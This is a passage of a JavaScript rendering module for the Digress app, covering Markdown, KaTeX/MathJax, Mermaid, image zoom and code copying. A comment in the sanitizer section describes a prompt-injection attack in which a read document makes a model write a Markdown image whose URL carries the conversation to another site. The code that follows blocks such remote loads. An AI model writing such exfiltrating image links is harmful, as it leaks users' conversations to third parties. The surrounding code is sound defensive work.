// Markdown, MathJax, Mermaid, remote-content sanitization, diagram/image zoom, and code-copy rendering for Digress.
import { formulaDefinitions, TEX_DELIMITERS } from './article-math.js';
import { esc, findQuotedCiteStart, mathSource, parseCitationAt, stubTrailingCite, trunc } from './text.js';
import { state, app, ic, rid, memoSet } from './state.js';
import { invalidate } from './redraw.js';
import { sandboxWorker, libText } from './sandbox.js';
import { cacheGet, cacheSet } from './rcache.js';
import { createWidgets } from './widget.js';
import { createFloatDrawer } from './float-widget.js';
import { unfoldSectionsFor } from './sections.js';

// Math: KaTeX draws it, synchronously, as it streams. A formula KaTeX can't parse (\begin{align} in $$…$$, \label,
// MathJax-only commands) is drawn by MathJax instead, in a worker in the sandbox (sandbox.js), and kept (rcache.js).
const KATEX_CDN = 'https://cdn.jsdelivr.net/npm/katex@0.19.1/dist/katex.min.js';
const KATEX_CSS = 'https://cdn.jsdelivr.net/npm/katex@0.19.1/dist/katex.min.css';
const MJ = 'https://cdn.jsdelivr.net/npm/mathjax@3.2.2/es5/', MJ_V = '3.2.2';
const MJ_FILES = ['startup.js', 'core.js', 'adaptors/liteDOM.js', 'input/tex-full.js', 'output/svg.js', 'output/svg/fonts/tex.js'];
// MathJax in a worker: no page there, so its lite adaptor; its own loader brings in its parts from the blob: URLs the
// sandbox made of them (__urls). html (\style, \href, \class, \cssId) and require (\require) are off: what it draws
// is inserted into the page, and is cleaned there too (cleanMath).
const MJ_RUNTIME = `
let PORT = null;
self.MathJax = {
  loader: { load: ['adaptors/liteDOM', 'input/tex-full', 'output/svg'], paths: { mathjax: 'MJ' },
    require: (f) => { const u = __urls[String(f).replace(/^MJ\\//, '')]; if (!u) throw new Error('MathJax asked for ' + f); importScripts(u); return {}; } },
  startup: { typeset: false, adaptor: 'liteAdaptor', document: '', pageReady: () => Promise.resolve() },
  tex: { packages: { '[-]': ['html', 'require'] }, autoload: { html: [], require: [] }, macros: { iddots: '\\\\mathinner{\\\\mkern1mu\\\\raise0.1em\\\\hbox{.}\\\\mkern2mu\\\\raise0.4em\\\\hbox{.}\\\\mkern2mu\\\\raise0.7em\\\\hbox{.}\\\\mkern1mu}', adots: '\\\\iddots' } },
  svg: { fontCache: 'local' },
};
self.onmessage = (e) => {
  if (PORT || !e.data || !e.data.port) return;
  PORT = e.data.port;
  try { importScripts(__urls['startup.js']); } catch (err) { PORT.postMessage({ failed: String(err && err.message || err) }); return; }
  MathJax.startup.promise.then(() => {
    self.postMessage('up');
    PORT.onmessage = async (ev) => {
      const { id, t, d, scoped } = ev.data || {};
      try {
        // A fresh input jax keeps imported definitions out of other formulas and conversations.
        const engine = MathJax._.mathjax.mathjax, startup = MathJax.startup;
        const doc = scoped && engine.document('', {InputJax: startup.getInputJax(), OutputJax: startup.output});
        const n = scoped ? await engine.handleRetriesFor(() => doc.convert(String(t), {format:'TeX', display:!!d}))
          : await MathJax.tex2svgPromise(String(t), { display: !!d });
        PORT.postMessage({ id, svg: startup.adaptor.outerHTML(n) });
      } catch (err) { PORT.postMessage({ id, error: String(err && err.message || err).slice(0, 300) }); }
    };
    PORT.postMessage({ ready: true });
  }, (err) => PORT.postMessage({ failed: String(err && err.message || err) }));
};
`;
const MERMAID_CDN = 'https://cdn.jsdelivr.net/npm/mermaid@12.4.1/dist/mermaid.min.js', MERMAID_V = '12.4.1';

export function normalizeDetails(md) {
  if (!md || !/<\/?(?:details|summary)\b/i.test(md)) return md;
  const parts = md.split(/(```[\s\S]*?(?:```|$)|`[^`\n]+`)/g);
  return parts.map((p, i) => {
    if (i % 2) return p;
    return p
      .replace(/(<\/summary>)[ \t]*(?:\n(?!\n)|(?=\S))/gi, '$1\n\n')
      .replace(/([^\n])\n?([ \t]*<\/details>)/gi, '$1\n\n$2');
  }).join('');
}

export function openDetailsFor(node) {
  let el = node && node.nodeType === 1 ? node : node && node.parentElement;
  let opened = unfoldSectionsFor(node);
  while (el) {
    if (el.tagName === 'DETAILS' && !el.open) { el.open = true; opened = true; }
    el = el.parentElement;
  }
  return opened;
}

export function protectMath(md, maths, onReplace) {
  const parts = md.split(/(```[\s\S]*?(?:```|$)|`[^`\n]+`)/g);
  let offset = 0;
  return parts.map((p, i) => {
    const start = offset; offset += p.length;
    if (i % 2) return p;
    return p.replace(TEX_DELIMITERS, (raw, a, b, c, d, at) => {
      const disp = a != null || b != null;
      maths.push({ t: (a ?? b ?? c ?? d).trim(), d: disp, raw });
      const k = `@@M${maths.length - 1}@@`;
      const replacement = disp ? `\n\n${k}\n\n` : k;
      onReplace?.(start + at, raw.length, replacement.length);
      return replacement;
    });
  }).join('');
}

// Insert temporary part markers between complete Markdown blocks. Parsing the whole
// token stream preserves lists, code fences and reference links across a chunk boundary.
function markedParts(src, maths, starts, marker) {
  let part = 0, delta = 0;
  const offsets = [];
  const protectedText = protectMath(src.replace(/\r\n?/g, '\n'), maths, (at, length, replacement) => {
    while (part < starts.length && starts[part] < at + length) {
      offsets.push(Math.min(starts[part++], at) + delta);
    }
    delta += replacement - length;
  });
  while (part < starts.length) offsets.push(starts[part++] + delta);
  const tokens = marked.lexer(protectedText), annotated = [];
  let cursor = 0;
  part = 0;
  for (const token of tokens) {
    const start = protectedText.indexOf(token.raw, cursor);
    if (start >= 0) cursor = start + token.raw.length;
    if (token.type !== 'space' && part < offsets.length && offsets[part] < cursor) {
      const first = part;
      while (part < offsets.length && offsets[part] < cursor) part++;
      annotated.push({type:'html',text:`<span data-cite-marker="${marker}" data-first="${first}" data-end="${part}"></span>\n`});
    }
    annotated.push(token);
  }
  annotated.links = tokens.links;
  return marked.parser(annotated);
}

function collectPartTargets(root, marker) {
  const parts = [];
  let heading = '';
  for (const el of [...root.children]) {
    if (/^H[1-6]$/.test(el.tagName)) heading = el.textContent.trim();
    if (el.dataset.citeMarker !== marker) continue;
    const target = el.nextElementSibling;
    if (target) {
      const title = /^H[1-6]$/.test(target.tagName) ? target.textContent.trim() : heading;
      const preview = trunc(target.textContent.replace(/\s+/g, ' ').trim(), 90);
      for (let i = Number(el.dataset.first); i < Number(el.dataset.end); i++) parts[i] = {target, heading: title, preview};
    }
    el.remove();
  }
  return parts;
}

// The clipboard API exists only on https or localhost; over plain http (a tailnet address)
// the older copy command still works, from a click. Resolves once copied, rejects if neither could.
export function copyText(text) {
  if (navigator.clipboard) return navigator.clipboard.writeText(text);
  return new Promise((ok, no) => {
    const ta = document.createElement('textarea');
    ta.value = text;
    ta.setAttribute('readonly', '');
    ta.style.cssText = 'position:fixed;top:0;left:0;opacity:0;pointer-events:none';
    document.body.appendChild(ta);
    const was = document.activeElement;
    ta.select();
    let done = false;
    try { done = document.execCommand('copy'); } catch (_) {}
    ta.remove();
    if (was && was.focus) was.focus({ preventScroll: true });
    done ? ok() : no();
  });
}

export function createRenderer() {
  marked.setOptions({ gfm: true, breaks: false });
  // Keep quoted references in one text node until linkPages can turn them into
  // links. Otherwise Markdown emphasis or a typeset variable splits the syntax.
  const replyMarkdown = new marked.Marked({ gfm: true, breaks: false, extensions: [{
    name: 'quotedReference', level: 'inline',
    start(src) { return findQuotedCiteStart(src); },
    tokenizer(src) {
      const doc = state.conv?.doc;
      const cite = parseCitationAt(src, 0, {
        quotedOnly: true,
        allowPdf: doc?.kind === 'pdf',
        allowPart: !!doc && doc.kind !== 'pdf',
      });
      if (!cite || ['(', '['].includes(src[cite.end])) return;
      return { type: 'quotedReference', raw: src.slice(0, cite.end) };
    },
    renderer(token) {
      return esc(token.raw.replace(/@@M(\d+)@@/g, (key, i) => this.parser.options.citationMaths[i]?.raw ?? key));
    },
  }] });


  // a stylesheet (by its CDN address, a key of LIBS): this server's copy, else the CDN's, both checked against its hash
  function loadCss(cdn) {
    const l = (window.LIBS || {})[cdn];
    return new Promise((ok, no) => {
      const add = (href) => {
        const e = document.createElement('link');
        e.rel = 'stylesheet'; e.href = href;
        if (l) { e.integrity = l[1]; e.crossOrigin = 'anonymous'; }
        e.onload = () => ok();
        e.onerror = () => { e.remove(); if (l && href !== cdn) add(cdn); else no(new Error('Could not load ' + cdn)); };
        document.head.appendChild(e);
      };
      add(l ? new URL(l[0], document.baseURI).href : cdn);
    });
  }
  let mathLoadP = null, mathCssReady = false;
  function hasLoadedKatexCss() {
    if (mathCssReady) return true;
    const link = document.querySelector('link[href*="katex"]');
    return !!(link && link.sheet);
  }
  function loadMath() {
    if (state.mathReady) return Promise.resolve();
    if (mathLoadP) return mathLoadP;
    if (window.katex && window.__mathReady && hasLoadedKatexCss()) { window.__mathReady(); return Promise.resolve(); }
    mathLoadP = Promise.all([
      hasLoadedKatexCss() ? null : loadCss(KATEX_CSS).then(() => { mathCssReady = true; }),
      window.katex ? null : app.loadScript(KATEX_CDN),
    ])
      .then(() => { mathLoadP = null; if (window.katex && window.__mathReady) window.__mathReady(); })
      .catch(() => { mathLoadP = null; });
    return mathLoadP;
  }

  /* MathJax's output is inserted after the reply was sanitized, so it's cleaned itself: the html and require packages
     are off (MJ_RUNTIME), and in case anything like them gets through, only MathJax's own ids, references (#MJX-…,
     its font cache) and mjx- classes survive, styles only if inert, and links are unwrapped. */
  function cleanMath(root) {
    for (const e of [root, ...root.querySelectorAll('*')]) {
      if (e.localName === 'a' && e !== root) { e.replaceWith(...e.childNodes); continue; }
      for (const at of [...e.attributes]) {
        const k = at.name.toLowerCase(), v = at.value;
        if (k === 'id' ? !/^MJX-/.test(v)
          : (k === 'href' || k === 'xlink:href') ? !/^#MJX-/.test(v)
          : k === 'class' ? !/^mjx-[\w-]+(?:\s+mjx-[\w-]+)*$/.test(v.trim())
          : k === 'style' ? /url|expression|\\|@|position|z-index|inset|top|left|right|bottom|transform/i.test(v)
          : /^on/i.test(k)) e.removeAttribute(at.name);
      }
    }
    return root;
  }
  // KaTeX: trust off (no \href, \url, \htmlClass…), so its output is its own markup; a parse error → null (MathJax's turn)
  const KATEX_MACROS = { '\\iddots': '\\mathinner{\\mkern1mu\\raisebox{0.1em}{.}\\mkern2mu\\raisebox{0.4em}{.}\\mkern2mu\\raisebox{0.7em}{.}\\mkern1mu}', '\\adots': '\\iddots' };
  const KOPTS = (d) => ({ displayMode: d, throwOnError: true, trust: false, strict: 'ignore', output: 'html', maxSize: 50, maxExpand: 1000, macros: { ...KATEX_MACROS } });
  const TEXC = new Map();
  function texHtml(t, d) {
    const k = (d ? 'D' : 'I') + t;
    if (TEXC.has(k)) return TEXC.get(k);
    let h = null;
    try { h = katex.renderToString(t, KOPTS(d)); } catch (e) { h = null; }
    memoSet(TEXC, k, h, 400);
    return h;
  }

  // MathJax, for what KaTeX can't parse: in the sandbox, started when first needed and ended after a minute unused
  const MJC = new Map(), MJP = new Map(), mjPend = new Map();
  let mjP = null, mjW = null, mjIdle = 0, mjSeq = 1;
  function mjStop(why) {
    if (mjW) mjW.terminate();
    mjW = null; mjP = null;
    for (const p of mjPend.values()) p.no(new Error(why));
    mjPend.clear();
  }
  function mjWorker() {
    if (mjP) return mjP;
    mjP = (async () => {
      const files = {};
      for (const f of MJ_FILES) files[f] = await libText(MJ + f);
      const w = await sandboxWorker({ files, runtime: MJ_RUNTIME, mode: 'scripts', name: 'digress-mathjax' });
      await new Promise((ok, no) => {
        const t = setTimeout(() => { w.terminate(); no(new Error('MathJax didn’t start.')); }, 30000);
        w.onerror = (m) => { clearTimeout(t); w.terminate(); no(new Error(m)); };
        w.onmessage = (e) => {
          if (e.data && e.data.ready) { clearTimeout(t); ok(); }
          else if (e.data && e.data.failed) { clearTimeout(t); w.terminate(); no(new Error(e.data.failed)); }
        };
      });
      w.onerror = (m) => mjStop(m);
      w.onmessage = (e) => {
        const m = e.data || {}, p = mjPend.get(m.id);
        if (!p) return;
        mjPend.delete(m.id);
        clearTimeout(p.t);
        m.error != null ? p.no(new Error(m.error)) : p.ok(String(m.svg || ''));
        mjRest();
      };
      mjW = w;
      return w;
    })().catch((e) => { mjP = null; throw e; });
    return mjP;
  }
  function mjRest() {
    clearTimeout(mjIdle);
    mjIdle = setTimeout(() => { if (!mjPend.size) mjStop('idle'); }, 60000);
  }
  // a formula drawn by MathJax, as cleaned markup: from memory, else this device's cache, else the worker
  function mjSvg(t, d, scoped = false) {
    const k = (scoped ? 'article|' : '') + (d ? 'D' : 'I') + t;
    if (MJP.has(k)) return MJP.get(k);
    const p = (async () => {
      const ck = `mj|${MJ_V}|${k}`;
      let svg = await cacheGet(ck);
      if (typeof svg !== 'string') {
        const w = await mjWorker();
        svg = await new Promise((ok, no) => {
          const id = mjSeq++;
          // a formula that never finishes (pathological macros) ends the worker; the next one starts it again
          const t2 = setTimeout(() => { mjPend.delete(id); no(new Error('MathJax took too long.')); mjStop('too long'); }, 10000);
          mjPend.set(id, { ok, no, t: t2 });
          w.postMessage({ id, t, d, scoped });
        });
        svg = cleanMathString(svg);
        if (svg) cacheSet(ck, svg);
      } else svg = cleanMathString(svg);
      if (!svg) throw new Error('MathJax drew nothing.');
      memoSet(MJC, k, svg, 300);
      return svg;
    })();
    p.catch(() => MJP.delete(k));
    memoSet(MJP, k, p, 300);
    return p;
  }
  function cleanMathString(svg) {
    const tp = document.createElement('template');
    tp.innerHTML = String(svg || '');
    const root = tp.content.firstElementChild;
    return root ? cleanMath(root).outerHTML : '';
  }

  /* What a model writes never makes the browser fetch anything by itself. A document being read can tell the model to
     write ![](https://site/?q=<the conversation>), and the browser would send that the moment the reply showed. So in
     replies, takeaways, cards and the guide (not the document itself, which the reader chose), DOMPurify is run with
     noRemote: an image from another site becomes a placeholder (remoteImg) showing where it's from, loaded only by its
     button; anything else that would load from another site (srcset, a poster, CSS url(), an svg image or use) is
     dropped. Links stay: they go nowhere until clicked. The placeholder's words are drawn by CSS (attr()), so the
     text that anchors count is the same as with the bare image. */
  let noRemote = false;
  const nearUrl = (u) => {
    const v = String(u || '').trim();
    if (!v || v[0] === '#' || /^(data|blob):/i.test(v)) return true;
    try { return new URL(v, location.href).origin === location.origin; } catch (e) { return false; }
  };
  // CSS loads a url( even without its closing parenthesis (up to the end of the declaration or sheet), so every
  // url( must be a complete one pointing here: one that isn't, or is left over, counts as remote.
  const URL_RE = /url\s*\(\s*(['"]?)([^'")]*)\1\s*\)/gi;
  const cssRemote = (css) => /\\|@import|image-set|src\s*:/i.test(css) || [...css.matchAll(URL_RE)].some((x) => !nearUrl(x[2])) || /url\s*\(/i.test(css.replace(URL_RE, ''));

  DOMPurify.addHook('uponSanitizeElement', (n, d) => {
    if (noRemote && d.tagName === 'style' && cssRemote(n.textContent || '')) n.textContent = '';
  });
  DOMPurify.addHook('uponSanitizeElement', (n, d) => {
    // a reply's input: only Markdown's task-list checkbox (a text field could pose as the app asking for a key)
    if (noRemote === 'reply' && d.tagName === 'input' && (n.getAttribute && (n.getAttribute('type') || '').toLowerCase()) !== 'checkbox' && n.parentNode) n.parentNode.removeChild(n);
  });
  DOMPurify.addHook('afterSanitizeAttributes', (n) => {
    if (!noRemote || !n.attributes) return;
    const tag = n.nodeName.toLowerCase();
    for (const a of [...n.attributes]) {
      const k = a.name.toLowerCase(), v = a.value;
      // a reply's own markup: no class but Markdown's language-* on code (the app's handlers and styles key on classes),
      // and inline style only from a short list of harmless properties (nothing that positions, layers or moves it)
      if (noRemote === 'reply' && k === 'class') {
        const keep = v.split(/\s+/).filter((c) => /^language-[\w+#.-]+$/.test(c)).join(' ');
        keep ? n.setAttribute('class', keep) : n.removeAttribute('class');
        continue;
      }
      if (noRemote === 'reply' && k === 'style') {
        const keep = replyStyle(v);
        if (!keep) { n.removeAttribute(a.name); continue; }
        if (keep !== v) n.setAttribute('style', keep);
      }
      const val = n.getAttribute(a.name);
      if (val == null) continue;
      if ((k === 'style' || /url\s*\(/i.test(val)) && cssRemote(val)) { n.removeAttribute(a.name); if (tag === 'img' && k === 'src' && !nearUrl(val)) n.setAttribute('data-rsrc', val); continue; }
      // (a src or href is judged by where it points, even when it also looks like CSS: "…?u=url(#x)" once slipped past)
      if (['srcset', 'poster', 'background', 'ping', 'lowsrc', 'dynsrc'].includes(k)) {
        if (k === 'srcset' && tag === 'img' && !n.getAttribute('src')) {
          const u = v.trim().split(/\s+/)[0];
          if (u && !nearUrl(u)) n.setAttribute('data-rsrc', u);
          else if (u) n.setAttribute('src', u);
        }
        n.removeAttribute(a.name);
      } else if ((k === 'src' || k === 'data' || (tag !== 'a' && (k === 'href' || k === 'xlink:href'))) && !nearUrl(v)) {
        if (tag === 'img') n.setAttribute('data-rsrc', v);
        n.removeAttribute(a.name);
      }
    }
  });

  // inline styles a reply may keep: nothing that can position, layer, move or size it over the app
  const REPLY_CSS = new Set(['color', 'background-color', 'text-align', 'font-weight', 'font-style', 'text-decoration', 'vertical-align', 'white-space', 'padding', 'border', 'border-radius', 'font-variant', 'letter-spacing', 'list-style-type']);
  function replyStyle(css) {
    return css.split(';').map((d) => d.trim()).filter((d) => {
      const i = d.indexOf(':');
      return i > 0 && REPLY_CSS.has(d.slice(0, i).trim().toLowerCase()) && !/url\s*\(|expression|\\|@/i.test(d);
    }).join('; ');
  }
  // what a reply's own markup may contain (Markdown plus a little HTML): none of the app's hooks, no stylesheets, forms or
  // ids, since the app's click handlers act on data- attributes and classes, and getElementById finds the first id
  const REPLY_CFG = { FORBID_TAGS: ['style', 'form', 'textarea', 'select', 'option', 'button', 'dialog', 'template', 'slot', 'iframe', 'frame', 'object', 'embed', 'base', 'meta', 'link'], FORBID_ATTR: ['id', 'name', 'formaction', 'form', 'popover', 'popovertarget', 'popovertargetaction', 'autofocus', 'contenteditable', 'tabindex', 'accesskey'], ALLOW_DATA_ATTR: false };
  // a reply (cfg left out) gets REPLY_CFG; Mermaid's own svg passes its config and keeps its styles and ids
  const purifyNoRemote = (html, cfg) => {
    noRemote = cfg ? true : 'reply';
    try { return DOMPurify.sanitize(html, cfg || REPLY_CFG); } finally { noRemote = false; }
  };

  const RIMG_OK = new Set();
  function remoteImg(im) {
    const url = im.dataset.rsrc;
    im.removeAttribute('data-rsrc');
    if (RIMG_OK.has(url)) {
      im.replaceWith(rimgBox(url, im.getAttribute('alt') || ''));
      return;
    }
    let host = '';
    try { host = new URL(url).host; } catch (e) {}
    const alt = (im.getAttribute('alt') || '').replace(/\s+/g, ' ').trim();
    const f = document.createElement('span');
    f.className = 'rimg';
    f.dataset.rurl = url;
    f.innerHTML = `<span class="rtx"></span><button class="ib" data-rload title="Load this image from ${esc(host || 'its site')}. Images in replies aren’t loaded until you ask, since an address can carry text from the conversation.">${ic('img')}</button>`;
    const t = f.firstChild;
    t.dataset.label = (alt ? 'Image: ' + alt : 'Image') + (host ? ' · from ' + host : '');
    t.dataset.url = url;
    t.title = url;
    im.replaceWith(f);
  }

  document.addEventListener('click', (e) => {
    const b = e.target.closest && e.target.closest('.rimg [data-rload]');
    if (!b) return;
    e.preventDefault();
    e.stopPropagation();
    const url = b.closest('.rimg').dataset.rurl;
    RIMG_OK.add(url);
    document.querySelectorAll('.rimg').forEach((f) => {
      if (f.dataset.rurl !== url) return;
      const a = f.querySelector('.rtx').dataset.label.replace(/^Image(: )?/, '').replace(/ · from .*$/, '');
      f.replaceWith(rimgBox(url, a));
    });
  }, true);

  const MM_BAR = `<div class="mm-bar"><span class="mm-ctl"><button type="button" data-mmz="out" title="Zoom out">${ic('minus')}</button><button type="button" data-mmz="in" title="Zoom in">${ic('plus')}</button><button type="button" data-mmz="fit" title="Fit the whole diagram">${ic('fit')}</button><span class="mm-sep"></span>` +
    [['l', 'left'], ['u', 'up'], ['d', 'down'], ['r', 'right']].map(([d, w]) => `<button type="button" data-mmz="${d}" title="Move ${w} (hold to keep going)">${ic('a' + d)}</button>`).join('') +
    `</span><button type="button" class="mm-tog" data-mmz="tog" title="Zoom into this diagram" aria-expanded="false">${ic('zoom')}</button><button type="button" class="mm-tog mm-full mm-side" data-mmz="side" title="Beside the conversation: keep it open next to the panes">${ic('side')}</button><button type="button" class="mm-tog mm-full" data-mmz="full" title="Full screen (Esc to close)">${ic('expand')}</button></div>`;

  function rimgBox(url, alt) {
    const box = document.createElement('span');
    box.className = 'rimgbox';
    const v = document.createElement('span');
    v.className = 'mm-view';
    const im = document.createElement('img');
    im.src = url;
    if (alt) im.alt = alt;
    im.title = 'Show larger';
    im.addEventListener('load', () => {
      if (box.dataset.k) mmZoom(box, +box.dataset.k);
      else mmState(box);
    });
    v.appendChild(im);
    box.appendChild(v);
    box.insertAdjacentHTML('beforeend', MM_BAR.replace('Zoom into this diagram', 'Zoom into this image'));
    return box;
  }

  document.addEventListener('click', (e) => {
    const im = e.target.closest && e.target.closest('.rimgbox:not([data-k]) .mm-view>img');
    if (!im) return;
    e.stopPropagation();
    e.preventDefault();
    app.lightbox({ url: im.currentSrc || im.src });
  }, true);

  const HLJS_CACHE = new Map(), HLJS_MAX = 120;
  function highlightCode(code, lang) {
    if (!window.hljs) return;
    const src = code.textContent, k = (lang || '') + '\0' + src;
    const hit = HLJS_CACHE.get(k);
    if (hit) { code.innerHTML = hit.h; code.className = hit.c; return; }
    try {
      hljs.highlightElement(code);
      memoSet(HLJS_CACHE, k, { h: code.innerHTML, c: code.className }, HLJS_MAX);
    } catch (e) {}
  }

  let cpyPress = null;
  function copyCode(b) {
    const code = b.parentElement.querySelector('pre code');
    if (!code) return;
    copyText(code.textContent.replace(/\n$/, '')).then(() => {
      b.classList.add('done');
      b.innerHTML = ic('check');
      b.title = 'Copied';
      clearTimeout(b.__t);
      b.__t = setTimeout(() => { b.classList.remove('done'); b.innerHTML = ic('copy'); b.title = 'Copy'; }, 1500);
    }, () => app.toast("Copy isn't allowed here"));
  }
  document.addEventListener('pointerdown', (e) => {
    const b = e.target.closest && e.target.closest('.cbx .cpy');
    if (!b) return;
    e.stopPropagation();
    e.preventDefault();
    cpyPress = { b, moved: false };
  }, true);
  document.addEventListener('pointerup', (e) => {
    const p = cpyPress;
    cpyPress = null;
    if (!p || !p.moved) return;
    const u = document.elementFromPoint(e.clientX, e.clientY);
    if (u && u.closest('.cbx .cpy') === p.b) copyCode(p.b);
  }, true);
  document.addEventListener('pointercancel', () => { cpyPress = null; }, true);
  document.addEventListener('click', (e) => {
    const b = e.target.closest && e.target.closest('.cbx .cpy');
    if (!b) return;
    e.preventDefault();
    e.stopPropagation();
    copyCode(b);
  }, true);

  let mermaidReady = null, mermaidOk = false;
  const mermaidSrc = new WeakMap();
  function typesetWidget(frag, onReady) {
    let needLoad = false;
    const renderTex = (raw, display) => {
      if (!state.mathReady) { needLoad = true; return null; }
      return texHtml(raw, display);
    };
    const makeSpan = (raw, display, html) => {
      const el = document.createElement(display ? 'div' : 'span');
      el.className = display ? 'w-tex-d' : 'w-tex';
      if (html != null) el.innerHTML = html;
      else el.textContent = display ? `$$${raw}$$` : `$${raw}$`;
      return el;
    };
    // 1. Explicit tex() elements (<span class="w-tex"> / <div class="w-tex-d">)
    for (const el of [...frag.querySelectorAll('.w-tex, .w-tex-d')]) {
      const display = el.classList.contains('w-tex-d');
      const raw = el.textContent || '';
      if (!raw.trim()) continue;
      const html = renderTex(raw, display);
      if (html != null) el.innerHTML = html;
    }
    // 2. Inline $...$ and display $$...$$ in HTML text nodes (skipping SVG/code)
    const walk = document.createTreeWalker(frag, NodeFilter.SHOW_TEXT);
    const nodes = [];
    for (let n = walk.nextNode(); n; n = walk.nextNode()) {
      if (!n.nodeValue || !n.nodeValue.includes('$')) continue;
      const p = n.parentElement;
      if (p && p.closest('svg, code, pre, .katex, .w-tex, .w-tex-d')) continue;
      nodes.push(n);
    }
    const re = /\$\$([\s\S]+?)\$\$|\$([^\s$](?:[^$\n]*?[^\s$])?)\$/g;
    for (const n of nodes) {
      const txt = n.nodeValue;
      re.lastIndex = 0;
      let m, last = 0;
      const parts = [];
      while ((m = re.exec(txt))) {
        const display = m[1] != null;
        const raw = display ? m[1] : m[2];
        // Skip plain currency like "$5 and $10" when the match starts with a digit and has no TeX/operators
        if (!display && /^\d[\d,.]*(?:\s+\S+)?$/.test(raw)) continue;
        if (m.index > last) parts.push(document.createTextNode(txt.slice(last, m.index)));
        const html = renderTex(raw, display);
        parts.push(makeSpan(raw, display, html));
        last = m.index + m[0].length;
      }
      if (parts.length) {
        if (last < txt.length) parts.push(document.createTextNode(txt.slice(last)));
        n.replaceWith(...parts);
      }
    }
    if (needLoad) loadMath().then(() => { if (onReady) onReady(); });
    return needLoad;
  }

  // Deferred rich content (math, Mermaid diagrams, interactive widgets) only hydrates inside visible mounted
  // containers: detached stacked panes, collapsed .pane.rail strips, and whichever view (#panes vs #cv) is hidden
  // stay cheap until actually shown.
  function isVisibleTarget(el) {
    if (!el) return false;
    if (el === document) return true;
    if (!el.isConnected) return false;
    if (el.closest('.pane.rail')) return false;
    const onCanvas = state.conv?.ui?.view === 'canvas';
    if (onCanvas && el.closest('#panes')) return false;
    if (!onCanvas && el.closest('#cv')) return false;
    return true;
  }

  function keepStreamBottom(box, fn) {
    const msg = box && box.closest && box.closest('.msg[data-mid]');
    const m = msg && state.conv && state.conv.msgs && state.conv.msgs[msg.dataset.mid];
    if (m && m.pending) {
      const cv = box.closest('#cv');
      if (cv) {
        const f = box.closest('.cfull');
        const stick = f && f.scrollHeight - f.scrollTop - f.clientHeight < 80;
        fn();
        if (stick) f.scrollTop = f.scrollHeight;
        return;
      }
      const pb = box.closest('.pb');
      const stick = pb && !pb.__touching && !pb.__userUp && pb.scrollHeight - pb.scrollTop - pb.clientHeight < 40;
      fn();
      if (stick) { pb.__autoScroll = true; pb.scrollTop = pb.scrollHeight; pb.__lastTop = pb.scrollTop; pb.__autoScroll = false; }
      return;
    }
    const sc = box && box.closest && box.closest('.pb, .wk-view, .cfull');
    const pe = sc && sc.closest && sc.closest('.pane');
    if (!sc || !sc.isConnected || !sc.clientHeight || (pe && (pe.classList.contains('rail') || pe.__jumping))) return fn();
    const sr = sc.getBoundingClientRect(), br = box.getBoundingClientRect();
    if (br.top >= sr.top || sc.scrollTop <= 2) return fn();
    // Box sits at least partly above the top of the scroller: anchor a visible element below it so
    // async height changes (Mermaid, widgets, MathJax) never shift the reader's view in Chromium or WebKit.
    let anchor = null, anchorY = 0;
    const spNode = pe && ((pe.__spot && pe.__spot.text && pe.__spot.text.node) || (pe.__wkSpot && pe.__wkSpot.node));
    const spOff = pe && ((pe.__spot && pe.__spot.text && pe.__spot.text.off) ?? (pe.__wkSpot && pe.__wkSpot.off));
    if (spNode && spNode.isConnected && sc.contains(spNode) && spNode.length) {
      const r0 = document.createRange(), off = Math.min(spOff || 0, spNode.length - 1);
      r0.setStart(spNode, off); r0.setEnd(spNode, off + 1);
      const q = r0.getClientRects()[0] || r0.getBoundingClientRect();
      if (q && q.height && q.bottom >= sr.top && q.top <= sr.bottom) { anchor = { node: spNode, off }; anchorY = q.top; }
    }
    if (!anchor) {
      const cand = [...sc.querySelectorAll('p,li,pre,blockquote,h1,h2,h3,h4,h5,h6,table,.mermaid-box,.wg-box')].find((x) => {
        if (x === box || box.contains(x) || x.contains(box)) return false;
        const r = x.getBoundingClientRect();
        return r.height > 0 && r.top >= br.bottom - 1 && r.bottom > sr.top + 4 && r.top < sr.bottom;
      });
      if (cand) { anchor = { el: cand }; anchorY = cand.getBoundingClientRect().top; }
    }
    fn();
    if (!anchor) return;
    let afterY = anchorY;
    if (anchor.node && anchor.node.isConnected && anchor.node.length) {
      const r1 = document.createRange(), off = Math.min(anchor.off, anchor.node.length - 1);
      r1.setStart(anchor.node, off); r1.setEnd(anchor.node, off + 1);
      const q = r1.getClientRects()[0] || r1.getBoundingClientRect();
      if (q && q.height) afterY = q.top;
    } else if (anchor.el && anchor.el.isConnected) {
      afterY = anchor.el.getBoundingClientRect().top;
    }
    const dy = afterY - anchorY;
    if (Math.abs(dy) > 0.5) {
      const isDoc = pe && pe.dataset.tid === 'doc', isWiki = pe && pe.dataset.tid === 'wiki';
      const wasRest = isDoc ? app.docView.restoring : isWiki ? pe.__wkRestoring : pe && pe.__restoring;
      if (isDoc) app.docView.restoring = true;
      else if (isWiki) pe.__wkRestoring = true;
      else if (pe) pe.__restoring = true;
      sc.scrollTop += dy;
      sc.__lastTop = sc.scrollTop;
      if (isDoc && app.docView.spot) app.docView.spot.top = sc.scrollTop;
      else if (isWiki) pe.__wkSpotTop = sc.scrollTop;
      else if (pe) pe.__spotTop = sc.scrollTop;
      if (!wasRest) {
        requestAnimationFrame(() => requestAnimationFrame(() => {
          if (isDoc) { app.docView.restoring = false; if (app.docView.spot) app.docView.spot.top = sc.scrollTop; }
          else if (isWiki) { pe.__wkRestoring = false; pe.__wkSpotTop = sc.scrollTop; }
          else if (pe) { pe.__restoring = false; pe.__spotTop = sc.scrollTop; }
        }));
      }
    }
  }

  let floatDrawer = null;
  const widgets = createWidgets({
    openSide: (o) => openSide(o),
    closeSide: () => closeSide(),
    readEnv: () => (floatDrawer ? floatDrawer.readEnv() : {}),
    pinFloat: (src) => { if (floatDrawer) floatDrawer.pinFromReply(src); },
    typesetWidget,
    isVisible: isVisibleTarget,
    keepStreamBottom,
  });
  floatDrawer = createFloatDrawer({
    mountFloating: widgets.mountFloating,
    mountPreview: widgets.mountPreview,
    sweep: widgets.sweep,
    setEnv: widgets.setEnv,
    openSide,
    closeSide,
  });

  // A stream can replace its unfinished tail many times before KaTeX loads.
  // Keep the parsed formula with its span without retaining discarded DOM.
  const pendingMath = new WeakMap();

  function typesetFormula(s, m, mathDefs) {
    const preamble = formulaDefinitions(m.t, mathDefs);
    const tex = preamble ? preamble.prefix + m.t : m.t;
    const h = preamble?.optionalDefault ? null : texHtml(tex, m.d);
    if (h != null) { s.innerHTML = h; return; }
    const k = (preamble ? 'article|' : '') + (m.d ? 'D' : 'I') + tex, done = MJC.get(k);
    if (done) { s.innerHTML = done; return; }
